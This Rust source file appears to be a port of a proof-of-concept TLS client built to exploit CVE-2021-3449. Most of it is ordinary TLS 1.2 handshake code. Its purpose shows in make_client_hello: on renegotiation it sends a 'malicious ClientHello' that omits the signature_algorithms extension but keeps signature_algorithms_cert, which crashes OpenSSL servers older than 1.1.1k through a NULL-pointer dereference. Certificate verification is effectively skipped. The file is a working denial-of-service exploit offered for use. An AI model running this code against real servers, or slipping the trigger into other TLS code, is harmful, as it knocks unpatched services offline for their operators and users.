// including the CVE-2021-3449 trigger logic. The the original code embeds *Conn in the
// handshake state; here Conn is passed as &mut to every step (same aliasing,
// no unsafe).
#![allow(dead_code)]
#![allow(clippy::field_reassign_with_default)]
#![allow(clippy::needless_borrows_for_generic_args)]
#![allow(clippy::collapsible_match)]
#![allow(clippy::redundant_clone)]

use rand::RngCore;

use crate::alert::*;
use crate::auth::type_and_hash_from_signature_scheme;
use crate::cipher_suites::{bulk_for_suite, cipher_suite_by_id, default_cipher_suites, mutual_cipher_suite, SUITE_TLS12};
use crate::common::*;
use crate::conn::Conn;
use crate::errors::{GoError, GoResult};
use crate::handshake_messages::{
    CertificateMsg, CertificateRequestMsg, ClientHelloMsg, ClientKeyExchangeMsg,
    FinishedMsg, NewSessionTicketMsg, ServerHandshakeMsg, ServerHelloDoneMsg,
    ServerHelloMsg,
};
use crate::key_agreement::KeyAgreement;
use crate::key_schedule::{curve_for_curve_id, generate_ecdhe_parameters};
use crate::prf::{
    keys_from_master_secret, master_from_pre_master_secret, FinishedHash,
};

fn unexpected(got: &ServerHandshakeMsg, wanted: &str) -> GoError {
    got.unexpected_message_error(wanted)
}

pub fn hostname_in_sni(name: &str) -> String {
    let mut host = name.to_string();
    if !host.is_empty() && host.starts_with('[') && host.ends_with(']') {
        host = host[1..host.len() - 1].to_string();
    }
    if let Some(i) = host.rfind('%') {
        if i > 0 {
            host = host[..i].to_string();
        }
    }
    if is_ip_address(&host) {
        return String::new();
    }
    let mut name = name.to_string();
    while !name.is_empty() && name.ends_with('.') {
        name = name[..name.len() - 1].to_string();
    }
    name
}

pub fn is_ip_address(host: &str) -> bool {
    parse_ipv4(host).is_some() || (host.contains(':') && parse_ipv6(host).is_some())
}

pub fn parse_ipv4(s: &str) -> Option<()> {
    let parts: Vec<&str> = s.split('.').collect();
    if parts.len() != 4 {
        return None;
    }
    for p in parts {
        if p.is_empty() || p.len() > 3 || !p.chars().all(|c| c.is_ascii_digit()) {
            return None;
        }
        if p.len() > 1 && p.starts_with('0') {
            return None;
        }
        let n: u32 = p.parse().ok()?;
        if n > 255 {
            return None;
        }
    }
    Some(())
}

fn parse_ipv6(s: &str) -> Option<()> {
    let (head, tail) = match s.split_once("::") {
        Some((h, t)) => (h, Some(t)),
        None => (s, None),
    };
    let check_side = |side: &str, allow_trailing_v4: bool| -> Option<usize> {
        let mut n = 0usize;
        let parts: Vec<&str> = side.split(':').collect();
        for (i, p) in parts.iter().enumerate() {
            if p.is_empty() {
                return None;
            }
            if p.contains('.') {
                if !allow_trailing_v4 || i != parts.len() - 1 || parse_ipv4(p).is_none() {
                    return None;
                }
                n += 2;
            } else {
                if p.len() > 4 || !p.chars().all(|c| c.is_ascii_hexdigit()) {
                    return None;
                }
                n += 1;
            }
        }
        Some(n)
    };
    let mut groups = check_side(head, tail.is_some())?;
    if let Some(t) = tail {
        groups += check_side(t, true)?;
    }
    if groups > 8 {
        return None;
    }
    Some(())
}

pub fn make_client_hello(
    config: &Config,
    rand: &mut rand::rngs::OsRng,
    handshakes: usize,
    client_finished: [u8; 12],
) -> GoResult<ClientHelloMsg> {
    if config.server_name.is_empty() && !config.insecure_skip_verify {
        return Err(GoError::msg(
            "tls: either ServerName or InsecureSkipVerify must be specified in the tls.Config",
        ));
    }

    // config.NextProtos is never set by the CLI (empty): no length checks fire.
    let next_protos_length = 0usize;
    if next_protos_length > 0xffff {
        return Err(GoError::msg("tls: NextProtos values too large"));
    }

    let supported_versions = config_supported_versions(config);
    if supported_versions.is_empty() {
        return Err(GoError::msg(
            "tls: no supported versions satisfy MinVersion and MaxVersion",
        ));
    }

    let mut client_hello_version = supported_versions[0];
    if client_hello_version > VERSION_TLS12 {
        client_hello_version = VERSION_TLS12;
    }

    let mut hello = ClientHelloMsg {
        vers: client_hello_version,
        random: vec![0u8; 32],
        session_id: vec![0u8; 32],
        compression_methods: vec![COMPRESSION_NONE],
        ocsp_stapling: true,
        scts: true,
        server_name: hostname_in_sni(&config.server_name),
        supported_curves: config_curve_preferences(config).to_vec(),
        supported_points: vec![POINT_FORMAT_UNCOMPRESSED],
        secure_renegotiation_supported: true,
        alpn_protocols: Vec::new(),
        supported_versions,
        ..Default::default()
    };

    if handshakes > 0 {
        hello.secure_renegotiation = client_finished.to_vec();
    }

    let possible_cipher_suites = default_cipher_suites();
    hello.cipher_suites = Vec::with_capacity(possible_cipher_suites.len());
    for suite_id in &possible_cipher_suites {
        if let Some(suite) = cipher_suite_by_id(*suite_id) {
            // Don't advertise TLS 1.2-only cipher suites unless
            // we're attempting TLS 1.2.
            if hello.vers < VERSION_TLS12 && suite.flags & SUITE_TLS12 != 0 {
                continue;
            }
            hello.cipher_suites.push(*suite_id);
        }
    }

    rand.fill_bytes(&mut hello.random);
    rand.fill_bytes(&mut hello.session_id);

    // CVE-2021-3449 exploit code.
    if hello.vers >= VERSION_TLS12 {
        if handshakes == 0 {
            eprintln!("sending initial ClientHello");
            hello.supported_signature_algorithms = supported_signature_algorithms().to_vec();
        } else {
            // OpenSSL pre-1.1.1k runs into a NULL-pointer dereference
            // if the supported_signature_algorithms extension is omitted,
            // but supported_signature_algorithms_cert is present.
            eprintln!("sending malicious ClientHello");
            hello.supported_signature_algorithms_cert =
                supported_signature_algorithms().to_vec();
        }
    }

    Ok(hello)
}

/// client path uses)
pub struct ClientHandshakeState {
    pub server_hello: ServerHelloMsg,
    pub hello: ClientHelloMsg,
    pub suite_id: u16,
    pub finished_hash: FinishedHash,
    pub master_secret: Vec<u8>,
}

pub fn client_handshake(conn: &mut Conn, config: &Config, rand: &mut rand::rngs::OsRng) -> GoResult<()> {
    // This may be a renegotiation handshake, in which case some fields
    // need to be reset.
    conn.clear_handshake_complete();

    let handshakes = conn.handshakes;
    let client_finished = conn.client_finished;

    let mut hello = make_client_hello(config, rand, handshakes, client_finished)?;

    // Ported from: loadSession — the CLI never sets ClientSessionCache, so
    // the original returns ("", nil) at the first branch: no ticket negotiation.
    let _ = &mut hello; // hello.ticketSupported remains false

    let hello_bytes = hello.marshal();
    let _ = conn.write_record(RECORD_TYPE_HANDSHAKE, &hello_bytes)?;

    let msg = conn.read_handshake()?;
    let server_hello = match msg {
        ServerHandshakeMsg::ServerHello(sh) => sh,
        other => {
            conn.send_alert(ALERT_UNEXPECTED_MESSAGE);
            return Err(unexpected(&other, ServerHelloMsg::go_type_name()));
        }
    };

    // Ported from: pickTLSVersion
    let peer_version = if server_hello.supported_version != 0 {
        server_hello.supported_version
    } else {
        server_hello.vers
    };
    let (vers, ok) = config_mutual_version(config, &[peer_version]);
    if !ok {
        conn.send_alert(ALERT_PROTOCOL_VERSION);
        return Err(GoError::msg(format!(
            "tls: server selected unsupported protocol version {:x}",
            peer_version
        )));
    }
    conn.vers = vers;
    conn.have_vers = true;
    conn.input.version = vers;
    conn.output.version = vers;

    let mut hs = ClientHandshakeState {
        server_hello,
        hello,
        suite_id: 0,
        finished_hash: FinishedHash::new(
            vers,
            cipher_suite_by_id(0).unwrap_or(&crate::cipher_suites::PLACEHOLDER_SUITE),
        ),
        master_secret: Vec::new(),
    };
    hs.handshake(conn, config, rand)?;
    Ok(())
}

impl ClientHandshakeState {
    pub fn handshake(&mut self, conn: &mut Conn, config: &Config, rand: &mut rand::rngs::OsRng) -> GoResult<()> {
        let is_resume = self.process_server_hello(conn)?;

        let suite = cipher_suite_by_id(self.suite_id)
            .ok_or_else(|| GoError::msg("tls: internal error: no suite"))?;
        self.finished_hash = FinishedHash::new(conn.vers, suite);

        // No client certificates configured: the handshake buffer is
        // discarded (original: `isResume || no certificates configured`).
        self.finished_hash.discard_handshake_buffer();

        self.finished_hash.write(&self.hello.marshal());
        self.finished_hash.write(&self.server_hello.marshal());

        conn.buffering = true;
        if is_resume {
            self.establish_keys(conn)?;
            self.read_session_ticket(conn)?;
            let server_finished = self.read_finished(conn)?;
            let client_finished = self.send_finished(conn)?;
            conn.flush()?;
            conn.client_finished = client_finished;
            conn.server_finished = server_finished;
        } else {
            self.do_full_handshake(conn, config, rand)?;
            self.establish_keys(conn)?;
            let client_finished = self.send_finished(conn)?;
            conn.flush()?;
            conn.client_finished = client_finished;
            self.read_session_ticket(conn)?;
            let server_finished = self.read_finished(conn)?;
            conn.server_finished = server_finished;
        }

        conn.set_handshake_complete();
        Ok(())
    }

    fn pick_cipher_suite(&mut self, conn: &mut Conn) -> GoResult<()> {
        let suite = mutual_cipher_suite(&self.hello.cipher_suites, self.server_hello.cipher_suite);
        match suite {
            None => {
                conn.send_alert(ALERT_HANDSHAKE_FAILURE);
                return Err(GoError::msg("tls: server chose an unconfigured cipher suite"));
            }
            Some(s) => self.suite_id = s.id,
        }
        conn.cipher_suite = self.suite_id;
        Ok(())
    }

    fn do_full_handshake(&mut self, conn: &mut Conn, config: &Config, rand: &mut rand::rngs::OsRng) -> GoResult<()> {
        let msg = conn.read_handshake()?;
        let mut cert_msg = match msg {
            ServerHandshakeMsg::Certificate(m) => m,
            other => {
                conn.send_alert(ALERT_UNEXPECTED_MESSAGE);
                return Err(unexpected(&other, CertificateMsg::go_type_name()));
            }
        };
        if cert_msg.certificates.is_empty() {
            conn.send_alert(ALERT_UNEXPECTED_MESSAGE);
            return Err(unexpected(
                &ServerHandshakeMsg::Certificate(cert_msg),
                CertificateMsg::go_type_name(),
            ));
        }
        self.finished_hash.write(&cert_msg.marshal());

        let handshakes = conn.handshakes;
        if handshakes == 0 {
            // If this is the first handshake on a connection, process and
            // (optionally) verify the server's certificates.
            let certs = verify_server_certificate(conn, config, &cert_msg.certificates)?;
            conn.peer_certificates = certs;
        } else {
            // This is a renegotiation handshake. We require that the server's
            // identity (i.e. leaf certificate) is unchanged and thus any
            // previous trust decision is still valid.
            if conn.peer_certificates[0].raw != cert_msg.certificates[0] {
                conn.send_alert(ALERT_BAD_CERTIFICATE);
                return Err(GoError::msg(
                    "tls: server's identity changed during renegotiation",
                ));
            }
        }

        let msg = conn.read_handshake()?;
        let mut msg = match msg {
            ServerHandshakeMsg::CertificateStatus(cs) => {
                // RFC4366 on Certificate Status Request: the server MAY
                // return a "certificate_status" message.
                if !self.server_hello.ocsp_stapling {
                    conn.send_alert(ALERT_UNEXPECTED_MESSAGE);
                    return Err(GoError::msg(
                        "tls: received unexpected CertificateStatus message",
                    ));
                }
                self.finished_hash.write(&cs.marshal());
                conn.ocsp_response = cs.response.clone();
                conn.read_handshake()?
            }
            other => other,
        };

        let suite = cipher_suite_by_id(self.suite_id).unwrap();
        let mut ka = crate::cipher_suites::ka_for_suite(suite.ka, conn.vers);

        if let ServerHandshakeMsg::ServerKeyExchange(skx) = &msg {
            self.finished_hash.write(&skx.marshal());
            let res = match &mut ka {
                KeyAgreement::Rsa => Err(GoError::msg("tls: unexpected ServerKeyExchange")),
                KeyAgreement::Ecdhe { .. } => ka.process_server_key_exchange_ecdhe(
                    config,
                    rand,
                    &self.hello,
                    &self.server_hello,
                    &conn.peer_certificates[0],
                    &skx.key,
                ),
            };
            if let Err(e) = res {
                conn.send_alert(ALERT_UNEXPECTED_MESSAGE);
                return Err(e);
            }
            msg = conn.read_handshake()?;
        }

        let mut cert_requested = false;
        if let ServerHandshakeMsg::CertificateRequest(cert_req) = &msg {
            cert_requested = true;
            // certificateRequestMsg.marshal returns m.raw (unmarshal cached it).
            self.finished_hash.write(&cert_req.raw.clone());
            let _ = certificate_request_info_from_msg(conn.vers, cert_req);
            msg = conn.read_handshake()?;
        }

        let shd = match msg {
            ServerHandshakeMsg::ServerHelloDone(m) => m,
            other => {
                conn.send_alert(ALERT_UNEXPECTED_MESSAGE);
                return Err(unexpected(&other, ServerHelloDoneMsg::go_type_name()));
            }
        };
        self.finished_hash.write(&shd.marshal());

        // If the server requested a certificate then we have to send a
        // Certificate message, even if it's empty because we don't have a
        // certificate to send.
        if cert_requested {
            let mut cert_out = CertificateMsg::default();
            cert_out.certificates = Vec::new();
            self.finished_hash.write(&cert_out.marshal());
            conn.write_record(RECORD_TYPE_HANDSHAKE, &cert_out.marshal())?;
        }

        let (pre_master_secret, ckx) = ka.generate_client_key_exchange(
            config,
            rand,
            &self.hello,
            &conn.peer_certificates[0],
        )?;
        if let Some(ckx) = ckx {
            let mut cke = ClientKeyExchangeMsg::default();
            cke.ciphertext = ckx;
            let raw = cke.marshal();
            self.finished_hash.write(&raw);
            conn.write_record(RECORD_TYPE_HANDSHAKE, &raw)?;
        }

        self.master_secret = master_from_pre_master_secret(
            conn.vers,
            suite,
            &pre_master_secret,
            &self.hello.random,
            &self.server_hello.random,
        );
        // config.writeKeyLog is a no-op (KeyLogWriter nil).

        self.finished_hash.discard_handshake_buffer();
        Ok(())
    }

    fn establish_keys(&mut self, conn: &mut Conn) -> GoResult<()> {
        let suite = cipher_suite_by_id(self.suite_id).unwrap();
        let (client_mac, server_mac, client_key, server_key, client_iv, server_iv) =
            keys_from_master_secret(
                conn.vers,
                suite,
                &self.master_secret,
                &self.hello.random,
                &self.server_hello.random,
                suite.mac_len,
                suite.key_len,
                suite.iv_len,
            );

        let (client_cipher, client_mac_fn, client_fixed_iv) = bulk_for_suite(
            suite,
            &client_key,
            &client_iv,
            &client_mac,
            conn.vers,
            false,
        );
        conn.output
            .prepare_cipher_spec(conn.vers, client_cipher, client_mac_fn, client_fixed_iv);
        let (server_cipher, server_mac_fn, server_fixed_iv) =
            bulk_for_suite(suite, &server_key, &server_iv, &server_mac, conn.vers, true);
        conn.input
            .prepare_cipher_spec(conn.vers, server_cipher, server_mac_fn, server_fixed_iv);
        Ok(())
    }

    fn process_server_hello(&mut self, conn: &mut Conn) -> GoResult<bool> {
        self.pick_cipher_suite(conn)?;

        if self.server_hello.compression_method != COMPRESSION_NONE {
            conn.send_alert(ALERT_UNEXPECTED_MESSAGE);
            return Err(GoError::msg(
                "tls: server selected unsupported compression format",
            ));
        }

        let handshakes = conn.handshakes;
        if handshakes == 0 && self.server_hello.secure_renegotiation_supported {
            conn.secure_renegotiation = true;
            if !self.server_hello.secure_renegotiation.is_empty() {
                conn.send_alert(ALERT_HANDSHAKE_FAILURE);
                return Err(GoError::msg(
                    "tls: initial handshake had non-empty renegotiation extension",
                ));
            }
        }

        if handshakes > 0 && conn.secure_renegotiation {
            let mut expected_secure_renegotiation = [0u8; 24];
            expected_secure_renegotiation[..12].copy_from_slice(&conn.client_finished);
            expected_secure_renegotiation[12..].copy_from_slice(&conn.server_finished);
            if self.server_hello.secure_renegotiation != expected_secure_renegotiation {
                conn.send_alert(ALERT_HANDSHAKE_FAILURE);
                return Err(GoError::msg(
                    "tls: incorrect renegotiation extension contents",
                ));
            }
        }

        let client_did_alpn = !self.hello.alpn_protocols.is_empty();
        let server_has_alpn = !self.server_hello.alpn_protocol.is_empty();

        if !client_did_alpn && server_has_alpn {
            conn.send_alert(ALERT_HANDSHAKE_FAILURE);
            return Err(GoError::msg(
                "tls: server advertised unrequested ALPN extension",
            ));
        }

        if server_has_alpn {
            conn.client_protocol = self.server_hello.alpn_protocol.clone();
            conn.client_protocol_fallback = false;
        }

        // Ported from: serverResumedSession — hs.session is always nil here,
        // so resumption never applies; return (false, nil).
        Ok(false)
    }

    fn read_finished(&mut self, conn: &mut Conn) -> GoResult<[u8; 12]> {
        conn.read_change_cipher_spec()?;

        let msg = conn.read_handshake()?;
        let mut server_finished_msg = match msg {
            ServerHandshakeMsg::Finished(m) => m,
            other => {
                conn.send_alert(ALERT_UNEXPECTED_MESSAGE);
                return Err(unexpected(&other, FinishedMsg::go_type_name()));
            }
        };

        let verify = self.finished_hash.server_sum(&self.master_secret);
        if verify.len() != server_finished_msg.verify_data.len()
            || verify[..] != server_finished_msg.verify_data[..]
        {
            conn.send_alert(ALERT_HANDSHAKE_FAILURE);
            return Err(GoError::msg("tls: server's Finished message was incorrect"));
        }
        self.finished_hash.write(&server_finished_msg.marshal());
        let mut out = [0u8; 12];
        out.copy_from_slice(&verify);
        Ok(out)
    }

    fn read_session_ticket(&mut self, conn: &mut Conn) -> GoResult<()> {
        if !self.server_hello.ticket_supported {
            return Ok(());
        }
        let msg = conn.read_handshake()?;
        let ticket_msg = match msg {
            ServerHandshakeMsg::NewSessionTicket(m) => m,
            other => {
                conn.send_alert(ALERT_UNEXPECTED_MESSAGE);
                return Err(unexpected(&other, NewSessionTicketMsg::go_type_name()));
            }
        };
        self.finished_hash.write(&ticket_msg.marshal());
        // hs.session is constructed but never stored (nil ClientSessionCache).
        let _ = ClientSessionState {
            session_ticket: ticket_msg.ticket.clone(),
            vers: conn.vers,
            cipher_suite: self.suite_id,
            master_secret: self.master_secret.clone(),
            server_certificates: conn.peer_certificates.clone(),
            received_at: std::time::SystemTime::now(),
        };
        Ok(())
    }

    fn send_finished(&mut self, conn: &mut Conn) -> GoResult<[u8; 12]> {
        conn.write_record(RECORD_TYPE_CHANGE_CIPHER_SPEC, &[1])?;

        let mut finished = FinishedMsg::default();
        finished.verify_data = self.finished_hash.client_sum(&self.master_secret);
        let raw = finished.marshal();
        self.finished_hash.write(&raw);
        conn.write_record(RECORD_TYPE_HANDSHAKE, &raw)?;
        let mut out = [0u8; 12];
        out.copy_from_slice(&finished.verify_data);
        Ok(out)
    }
}

fn verify_server_certificate(
    conn: &mut Conn,
    config: &Config,
    certificates: &[Vec<u8>],
) -> GoResult<Vec<CertificateDer>> {
    let mut certs = Vec::with_capacity(certificates.len());
    for asn1_data in certificates {
        let cert = match crate::x509::parse_certificate(asn1_data) {
            Ok(c) => c,
            Err(e) => {
                conn.send_alert(ALERT_BAD_CERTIFICATE);
                return Err(GoError::msg(format!(
                    "tls: failed to parse certificate from server: {}",
                    e
                )));
            }
        };
        certs.push(cert);
    }

    if !config.insecure_skip_verify {
        // Chain verification is unreachable in the PoC (the CLI always sets
        // InsecureSkipVerify); ported as an explicit error rather than silent.
        conn.send_alert(ALERT_BAD_CERTIFICATE);
        return Err(GoError::msg(
            "tls: chain verification is not implemented in this port",
        ));
    }

    match &certs[0].public_key {
        PublicKeyInfo::Rsa(_) | PublicKeyInfo::Ecdsa(_) | PublicKeyInfo::Ed25519(_) => {}
        PublicKeyInfo::Unsupported(name) => {
            conn.send_alert(ALERT_UNSUPPORTED_CERTIFICATE);
            return Err(GoError::msg(format!(
                "tls: server's certificate contains an unsupported type of public key: {}",
                name
            )));
        }
    }

    Ok(certs)
}

// (only the SignatureSchemes computation is observable-relevant; the
// CertificateRequestInfo itself is unused because no client certificate is
// configured, mirroring getClientCertificate returning an empty chain).
fn certificate_request_info_from_msg(_vers: u16, cert_req: &CertificateRequestMsg) -> Vec<SignatureScheme> {
    let mut rsa_avail = false;
    let mut ec_avail = false;
    for &cert_type in &cert_req.certificate_types {
        if cert_type == CERT_TYPE_RSA_SIGN {
            rsa_avail = true;
        } else if cert_type == CERT_TYPE_ECDSA_SIGN {
            ec_avail = true;
        }
    }
    if !cert_req.has_signature_algorithm {
        return match (rsa_avail, ec_avail) {
            (true, true) => vec![
                ECDSA_WITH_P256_AND_SHA256,
                ECDSA_WITH_P384_AND_SHA384,
                ECDSA_WITH_P521_AND_SHA512,
                PKCS1_WITH_SHA256,
                PKCS1_WITH_SHA384,
                PKCS1_WITH_SHA512,
                PKCS1_WITH_SHA1,
            ],
            (true, false) => vec![PKCS1_WITH_SHA256, PKCS1_WITH_SHA384, PKCS1_WITH_SHA512, PKCS1_WITH_SHA1],
            (false, true) => vec![
                ECDSA_WITH_P256_AND_SHA256,
                ECDSA_WITH_P384_AND_SHA384,
                ECDSA_WITH_P521_AND_SHA512,
            ],
            (false, false) => Vec::new(),
        };
    }
    let mut out = Vec::new();
    for &sig_scheme in &cert_req.supported_signature_algorithms {
        let sig_type = type_and_hash_from_signature_scheme(sig_scheme).map(|(t, _)| t);
        match sig_type {
            Err(_) => continue,
            Ok(t) => match t {
                SIGNATURE_ECDSA | SIGNATURE_ED25519 => {
                    if ec_avail {
                        out.push(sig_scheme);
                    }
                }
                SIGNATURE_RSA_PSS | SIGNATURE_PKCS1V15 => {
                    if rsa_avail {
                        out.push(sig_scheme);
                    }
                }
                _ => {}
            },
        }
    }
    out
}

// Silence unused-import lints for curve helpers referenced indirectly.
#[allow(unused)]
fn _keep_key_schedule() {
    let _ = (curve_for_curve_id(crate::common::CURVE_P256), generate_ecdhe_parameters);
}

// Used by tls.rs for IP-literal detection.
pub use is_ip_address as hostname_in_sni_check_ipv6;
